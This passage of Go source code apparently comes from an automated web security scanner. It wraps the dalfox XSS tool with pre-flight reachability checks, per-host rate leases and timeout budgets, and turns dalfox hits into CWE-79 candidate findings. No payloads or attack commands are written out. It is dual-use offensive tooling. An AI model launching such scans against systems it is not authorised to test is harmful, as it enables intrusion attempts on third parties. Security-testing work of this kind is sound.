		if scanned >= maxDalfoxURLs {
			failures = append(failures, u+": skipped (dalfox scan cap reached; pre-flight pool wider than scan budget)")
			continue
		}
		params, reachable := dalfoxReflectingParams(u, header)
		if reachable && len(params) == 0 {
			skippedURLs = append(skippedURLs, u)
			continue
		}
		if !reachable {
			// The target never answers: dalfox itself exits 0
			// with 0 hits on an unreachable URL (verified live
			// 2026-11-27: 127.0.0.1:1 prints "[E] Request
			// failed" yet exits 0), so without this check an
			// untested URL looks clean. Pre-flight timeout
			// matches dalfox's per-request timeout (10s): a
			// slower server is one dalfox cannot usefully scan
			// either.
			failures = append(failures, u+": unreachable (pre-flight GET failed)")
			continue
		}
		// Lane B: dalfox reserves its slice of the aggregate
		// per-host budget like nuclei; delay follows the grant.
		hosts := core.HostsFromURLs([]string{u})
		leaseCtx, leaseCancel := context.WithTimeout(core.HuntContext(), 2*time.Minute)
		lease, leaseErr := core.AcquireSubprocessRate(leaseCtx, hosts, 5, 5)
		leaseCancel()
		if leaseErr != nil {
			failures = append(failures, u+": "+leaseErr.Error())
			continue
		}
		scanned++
		argv := dalfoxArgvMajorParams(path, u, header, lease.Rate, major, params, payloadFile)
		argv = strategy.ApplyFragments(argv, strat)
		perURLTimeout := dalfoxTimeout
		if timeouts > 0 {
			perURLTimeout = dalfoxTimeout / 2
		}
		if remaining := dalfoxTotalBudget - time.Since(dalfoxStart); remaining < perURLTimeout {
			perURLTimeout = remaining
		}
		// Lane C toolwatch: soft=per-URL bound, hard cap =
		// remaining total budget (extension on progress can
		// never outlive the lane budget).
		ctx, cancel := context.WithCancel(core.HuntContext())
		events.Emit(events.ToolStart(argv))
		start := time.Now()
		cmd := boundToolCmd(exec.CommandContext(ctx, argv[0], argv[1:]...))
		hardCap := dalfoxTotalBudget - time.Since(dalfoxStart)
		watched := runWatchedCmd(ctx, cancel, cmd, "dalfox", argv, perURLTimeout, hardCap, nil)
		out, runErr := watched.Out, watched.Err
		stderrBuf := watched.Stderr
		timedOut := watched.TimedOut() || ctx.Err() != nil
		cancel()
		ms := time.Since(start).Milliseconds()
		exit := -1
		if cmd.ProcessState != nil {
			exit = cmd.ProcessState.ExitCode()
		}
		{
			errStr := ""
			if timedOut {
				errStr = watchNote("dalfox", perURLTimeout, watched.Verdict)
			} else if runErr != nil {
				errStr = runErr.Error()
			}
			recordExternalToolRun("dalfox", argv, exit, ms, out, stderrBuf, errStr)
		}
		core.ReportSubprocessOutcome(hosts, string(out)+string(stderrBuf))
		core.AddToolRequestsEstimate(int64(lease.Rate) * ms / 1000)
		lease.Release()
		hits := parseDalfox(out) // partial stdout counts, even on timeout
		if timedOut {
			timeouts++
		}
		if timedOut && len(hits) == 0 {
			events.Emit(events.ToolDone(argv, -1, ms, watchNote("dalfox", perURLTimeout, watched.Verdict)+" on "+u))
			failures = append(failures, u+": "+reasonOr(watched.Verdict))
			continue
		}
		if runErr != nil && len(hits) == 0 {
			// exit 1 with parseable findings is findings, not failure.
			events.Emit(events.ToolDone(argv, exit, ms, "dalfox failed on "+u+": "+tailString(string(out), 200)))
			failures = append(failures, u+": "+runErr.Error())
			continue
		}
		note := fmt.Sprintf("dalfox: %d XSS finding(s) on %s", len(hits), u)
		if len(hits) > 0 {
			note += " - payload " + tailString(hits[0].Payload, 80)
		}
		events.Emit(events.ToolDone(argv, exit, ms, note))
		for _, h := range hits {
			n++
			sum := sha256.Sum256([]byte(h.Payload))
			param := h.Param
			if param == "" {
				param = firstQueryParam(u)
			}
			kind := "reflected"
			if h.Type == "V" {
				kind = "verified"
			}
			if h.Type == "A" {
				kind = "ast"
			}
			cands = append(cands, core.Candidate{
				ID:       fmt.Sprintf("EV-DALFOX-%03d", n),
				Module:   "tools_dalfox",
				Title:    "Dalfox reflected XSS (candidate) on " + u,
				URL:      u,
				Severity: "Medium",
				// Xss lane: --skip-headless is always set, so
				// R/A hits are reflection/AST only - Low
				// confidence until cross-confirm; a verified
				// (V) hit keeps Medium.
				Confidence: map[bool]string{true: "Medium", false: "Low"}[h.Type == "V"],
				OWASP:      "A03",
				CWE:        "CWE-79",
				Proof: fmt.Sprintf("payload-ref=dalfox:%s param=%s | dalfox %s XSS payload on %s (headless verification skipped)",
					hex.EncodeToString(sum[:]), param, kind, u),
			})
		}
	}
	if len(cands) == 0 && scanned == 0 && len(skippedURLs) == 0 && len(failures) > 0 {
		return nil, "", fmt.Errorf("dalfox failed on all %d URL(s): %s", len(urls), strings.Join(failures, "; "))
	}
	if len(cands) == 0 && scanned == 0 && len(failures) == 0 && len(skippedURLs) > 0 {
		return nil, fmt.Sprintf("dalfox: no raw-reflecting params on %d URL(s) - dalfox not run (encoded/non-reflecting reflection is graded by h16; this is not an XSS all-clear)", len(skippedURLs)), nil
	}
	if len(cands) == 0 && len(failures) > 0 {
		// Partial failure with zero findings (Juice reviews:
		// 1 timeout + 1 clean run) used to return (nil, "", nil)
		// - the timeout vanished from the hunt log. Surface it
		// as the skip note. Candidates are empty here, so the
		// caller drops nothing by taking the skip branch.
		return nil, "dalfox: " + strings.Join(failures, "; "), nil
	}
	return cands, "", nil
}

// tailString returns the last n characters of s.
func tailString(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[len(s)-n:]
}
